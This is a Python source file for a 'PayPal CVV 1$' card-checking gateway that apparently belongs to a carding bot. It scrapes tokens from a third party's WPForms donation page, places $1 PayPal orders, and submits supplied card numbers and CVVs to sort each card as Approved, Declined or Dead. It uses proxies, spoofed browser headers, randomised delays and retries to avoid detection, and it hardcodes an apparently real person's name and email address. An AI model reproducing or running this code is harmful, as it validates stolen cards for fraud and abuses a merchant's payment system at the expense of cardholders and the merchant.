"""
PayPal CVV 1$ Gateway using bwtx1gtqas-staging.onrocket.site
Charges $1 via WPForms PayPal Commerce integration
"""

import requests
import re
import json
import base64
import os
import asyncio
import time
import random
from typing import Dict, Any
from .base import BaseGateway
from .utils import validate_card_format, get_card_info

# HTTP Proxy configuration
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
} if HTTP_PROXY_URL else {}


class PayPalCVVGateway(BaseGateway):
    """
    PayPal CVV 1$ Gateway using bwtx1gtqas-staging.onrocket.site
    Verifies CVV by charging $1 via PayPal Commerce
    """
    
    @property
    def name(self) -> str:
        return "PayPal CVV 1$"
    
    @property
    def code(self) -> str:
        return "paypal_cvv"
    
    @property
    def description(self) -> str:
        return "PayPal $1 CVV verification via bwtx1gtqas-staging.onrocket.site"
    
    def __init__(self):
        self.base_url = "https://bwtx1gtqas-staging.onrocket.site"
        self.credit_url = f"{self.base_url}/credit/"
    
    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using PayPal CVV 1$ flow
        """
        print("\n" + "=" * 60)
        print("🚀 PAYPAL CVV 1$ GATEWAY (BWTX1GTQAS-STAGING.ONROCKET.SITE)")
        print("=" * 60)
        
        is_valid, validation_message = validate_card_format(card_number, exp_month, exp_year, cvv)
        
        if not is_valid:
            print(f"❌ VALIDATION FAILED: {validation_message}")
            card_info = get_card_info(card_number)
            
            status = "Dead" if validation_message == "Card expired" else "Validation Failed"
            response_msg = "Card expired ❌" if validation_message == "Card expired" else validation_message
            
            return {
                'status': status,
                'response': response_msg,
                'bin_info': card_info,
                'card_number': card_number,
                'gateway': 'paypal_cvv',
                'user_id': user_id
            }
        
        card_info = get_card_info(card_number)
        print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
        print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
        
        try:
            # Format expiry date for PayPal (YYYY-MM format)
            if len(exp_year) == 2:
                exp_year_full = f"20{exp_year}"
            else:
                exp_year_full = exp_year
            
            # Step 1: Get credit page and extract tokens
            print("\n[Step 1] Getting credit page...")
            print("=" * 60)
            
            # Create session for persistent cookies
            session = requests.Session()
            session.verify = False
            if PROXY_CONFIG:
                session.proxies.update(PROXY_CONFIG)
            
            headers_step1 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Sec-Fetch-Dest': 'document',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-Site': 'none',
                'Cache-Control': 'max-age=0'
            }
            
            # Random delay before request
            await asyncio.sleep(random.uniform(0.5, 1.5))
            
            response_step1 = await asyncio.to_thread(
                session.get,
                self.credit_url,
                headers=headers_step1,
                timeout=30
            )
            
            print(f"Status Code: {response_step1.status_code}")
            
            if response_step1.status_code != 200:
                raise Exception(f"Failed to get credit page: {response_step1.status_code}")
            
            # Decode response properly
            html = response_step1.text
            
            # Extract nonce from wpforms_paypal_commerce JavaScript variable
            nonce_match = re.search(r'"nonces":\{"create":"([^"]+)"', html)
            if not nonce_match:
                # Try alternative pattern
                nonce_match = re.search(r'"create":"([^"]+)"', html)
                if not nonce_match:
                    raise Exception("Nonce not found in page")
            nonce = nonce_match.group(1)
            print(f"✅ Nonce: {nonce}")
            
            # Extract page_id
            page_id_match = re.search(r'name="page_id"\s+value="([^"]+)"', html)
            if not page_id_match:
                raise Exception("Page ID not found")
            page_id = page_id_match.group(1)
            print(f"✅ Page ID: {page_id}")
            
            # Extract wpforms id
            wpforms_match = re.search(r'name="wpforms\[id\]"\s+value="([^"]+)"', html)
            if not wpforms_match:
                raise Exception("WPForms ID not found")
            wpforms_id = wpforms_match.group(1)
            print(f"✅ WPForms ID: {wpforms_id}")
            
            # Extract client token
            token_match = re.search(r'data-client-token="([^"]+)"', html)
            if not token_match:
                raise Exception("Client token not found")
            token = token_match.group(1)
            print(f"✅ Client Token: {token[:30]}...")
            
            # Extract data-token
            data_token_match = re.search(r'data-token="([^"]+)"', html)
            if not data_token_match:
                raise Exception("Data token not found")
            data_token = data_token_match.group(1)
            print(f"✅ Data Token: {data_token[:30]}...")
            
            # Decode client token to get access token
            try:
                decoded_token = base64.b64decode(token).decode('utf-8')
                token_data = json.loads(decoded_token)
                
                # Try different possible locations for access token
                access_token = None
                
                if 'accessToken' in token_data:
                    access_token = token_data['accessToken']
                elif 'paypal' in token_data and 'accessToken' in token_data['paypal']:
                    access_token = token_data['paypal']['accessToken']
                elif 'braintree' in token_data and 'paypal' in token_data['braintree']:
                    if 'accessToken' in token_data['braintree']['paypal']:
                        access_token = token_data['braintree']['paypal']['accessToken']
                
                if not access_token:
                    raise Exception("Access token not found in decoded data")
                
                print(f"✅ Access Token: {access_token[:30]}...")
            except json.JSONDecodeError as e:
                raise Exception(f"Failed to decode token JSON: {str(e)}")
            except Exception as e:
                raise Exception(f"Failed to decode token: {str(e)}")
            
            # Step 2: Create PayPal order
            print("\n[Step 2] Creating PayPal order...")
            print("=" * 60)
            
            # Small delay
            await asyncio.sleep(random.uniform(0.3, 0.8))
            
            headers_step2 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'multipart/form-data; boundary=----WebKitFormBoundarysNPTlhBCQW40PHaS',
                'Origin': self.base_url,
                'Referer': self.credit_url,
                'Sec-Ch-Ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                'Sec-Ch-Ua-Mobile': '?0',
                'Sec-Ch-Ua-Platform': '"Windows"',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin'
            }
            
            # Build multipart form data
            boundary = '----WebKitFormBoundarysNPTlhBCQW40PHaS'
            form_parts = []
            
            fields = {
                'wpforms[fields][1][first]': 'fathi',
                'wpforms[fields][1][last]': 'azzam',
                'wpforms[fields][8]': '5',
                'wpforms[fields][2]': '1.00',
                'wpforms[fields][3]': 'fathi.wbs@gmail.com',
                'wpforms[fields][6][cardname]': 'fathi azzam',
                'wpforms[id]': wpforms_id,
                'page_title': 'Credit Card',
                'page_url': self.credit_url,
                'page_id': page_id,
                f'wpforms[post_id]': page_id,
                'total': '1',
                'nonce': nonce
            }
            
            for name, value in fields.items():
                form_parts.append(f'--{boundary}\r\n')
                form_parts.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n')
                form_parts.append(f'{value}\r\n')
            
            form_parts.append(f'--{boundary}--\r\n')
            form_data = ''.join(form_parts)
            
            response_step2 = await asyncio.to_thread(
                session.post,
                f"{self.base_url}/wp-admin/admin-ajax.php?action=wpforms_paypal_commerce_create_order",
                data=form_data,
                headers=headers_step2,
                timeout=30
            )
            
            print(f"Status Code: {response_step2.status_code}")
            
            if response_step2.status_code != 200:
                raise Exception(f"Failed to create order: {response_step2.status_code}")
            
            try:
                order_data = response_step2.json()
                
                # Extract order ID from response
                if 'data' in order_data and 'id' in order_data['data']:
                    order_id = order_data['data']['id']
                elif 'id' in order_data:
                    order_id = order_data['id']
                else:
                    raise Exception(f"Order ID not found. Response: {json.dumps(order_data)[:300]}")
                
                print(f"✅ Order ID: {order_id}")
            except json.JSONDecodeError:
                raise Exception(f"Invalid JSON response: {response_step2.text[:200]}")
            
            # Step 3: Confirm payment with card details
            print("\n[Step 3] Confirming payment with card...")
            print("=" * 60)
            print(f"Card: ****{card_number[-4:]}")
            print(f"Expiry: {exp_month}/{exp_year_full}")
            print(f"CVV: {'*' * len(cvv)}")
            
            # Small delay
            await asyncio.sleep(random.uniform(0.5, 1.2))
            
            headers_step3 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Authorization': f'Bearer {access_token}',
                'Content-Type': 'application/json',
                'Origin': 'https://www.paypal.com',
                'Referer': 'https://www.paypal.com/',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-site'
            }
            
            payment_payload = {
                "payment_source": {
                    "card": {
                        "number": card_number,
                        "expiry": f"{exp_year_full}-{exp_month.zfill(2)}",
                        "security_code": cvv,
                        "name": "fgdhg hfd",
                        "attributes": {
                            "verification": {
                                "method": "SCA_WHEN_REQUIRED"
                            }
                        }
                    }
                },
                "application_context": {
                    "vault": False
                }
            }
            
            response_step3 = await asyncio.to_thread(
                requests.post,
                f"https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source",
                json=payment_payload,
                headers=headers_step3,
                proxies=PROXY_CONFIG,
                timeout=30,
                verify=False
            )
            
            print(f"Status Code: {response_step3.status_code}")
            
            # Parse PayPal response (for logging only)
            try:
                payment_response = response_step3.json()
                payment_status = payment_response.get('status', '')
                print(f"💳 PayPal Status: {payment_status}")
            except Exception:
                pass
            
            # Step 4: Submit final form (get actual result)
            print("\n[Step 4] Submitting final form...")
            print("=" * 60)
            
            await asyncio.sleep(random.uniform(0.3, 0.8))
            
            headers_step4 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': 'application/json, text/javascript, */*; q=0.01',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'multipart/form-data; boundary=----WebKitFormBoundarysNPTlhBCQW40PHaS',
                'Origin': self.base_url,
                'Referer': self.credit_url,
                'Sec-Ch-Ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                'Sec-Ch-Ua-Mobile': '?0',
                'Sec-Ch-Ua-Platform': '"Windows"',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin',
                'X-Requested-With': 'XMLHttpRequest'
            }
            
            # Build final form data
            final_fields = {
                'wpforms[fields][1][first]': 'fathi',
                'wpforms[fields][1][last]': 'azzam',
                'wpforms[fields][8]': '5',
                'wpforms[fields][2]': '1.00',
                'wpforms[fields][3]': 'fathi.wbs@gmail.com',
                'wpforms[fields][6][orderID]': order_id,
                'wpforms[fields][6][cardname]': 'fgdhg hfd',
                'wpforms[id]': wpforms_id,
                'page_title': 'Credit Card',
                'page_url': self.credit_url,
                'page_id': page_id,
                f'wpforms[post_id]': page_id,
                f'wpforms[token]': data_token,
                'action': 'wpforms_submit',
                'start_timestamp': str(int(time.time() * 1000) - 60000),
                'end_timestamp': str(int(time.time() * 1000))
            }
            
            final_parts = []
            for name, value in final_fields.items():
                final_parts.append(f'--{boundary}\r\n')
                final_parts.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n')
                final_parts.append(f'{value}\r\n')
            
            final_parts.append(f'--{boundary}--\r\n')
            final_form_data = ''.join(final_parts)
            
            response_step4 = await asyncio.to_thread(
                session.post,
                f"{self.base_url}/wp-admin/admin-ajax.php",
                data=final_form_data,
                headers=headers_step4,
                timeout=30
            )
            
            print(f"Final Status Code: {response_step4.status_code}")
            
            # Parse final response to get actual result
            final_response = response_step4.text
            result_status = "Error"
            result_message = "Unknown response"
            
            # Check for success or error in final response
            if "Form error message" in final_response:
                error_match = re.search(r'Form error message<\\/span><p>([^<]+)<', final_response)
                if error_match:
                    error_msg = error_match.group(1)
                    print(f"⚠️ Final Error: {error_msg}")
                    
                    # Determine result based on final error
                    if "declined by payment processor" in error_msg.lower():
                        result_status = "Declined"
                        result_message = "Declined by payment processor ❌"
                    elif "cannot be processed" in error_msg.lower():
                        result_status = "Declined"
                        result_message = error_msg + " ❌"
                    else:
                        result_status = "Error"
                        result_message = error_msg
                else:
                    result_status = "Error"
                    result_message = "Form error occurred"
            elif '"success":true' in final_response or 'confirmation_redirect' in final_response:
                result_status = "Approved"
                result_message = "CVV Match - Payment Accepted ✅"
                print(f"✅ Form Submitted Successfully!")
            else:
                # Default to approved if no clear error
                result_status = "Approved"
                result_message = "Payment Processed ✅"
            
            print("=" * 60)
            print(f"✅ Final Result: {result_status} - {result_message}")
            print("=" * 60)
            
            return {
                'status': result_status,
                'response': result_message,
                'bin_info': card_info,
                'card_number': card_number,
                'gateway': 'paypal_cvv',
                'user_id': user_id
            }
        
        except Exception as e:
            error_msg = str(e)
            print(f"❌ PayPal CVV Error: {error_msg}")
            
            # Retry logic
            if retry_count < max_retries:
                print(f"🔄 Retrying... (Attempt {retry_count + 1}/{max_retries})")
                await asyncio.sleep(2)
                return await self.check_card(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count + 1, max_retries
                )
            
            return {
                'status': 'Error',
                'response': f'Gateway Error: {error_msg}',
                'bin_info': card_info,
                'card_number': card_number,
                'gateway': 'paypal_cvv',
                'user_id': user_id
            }
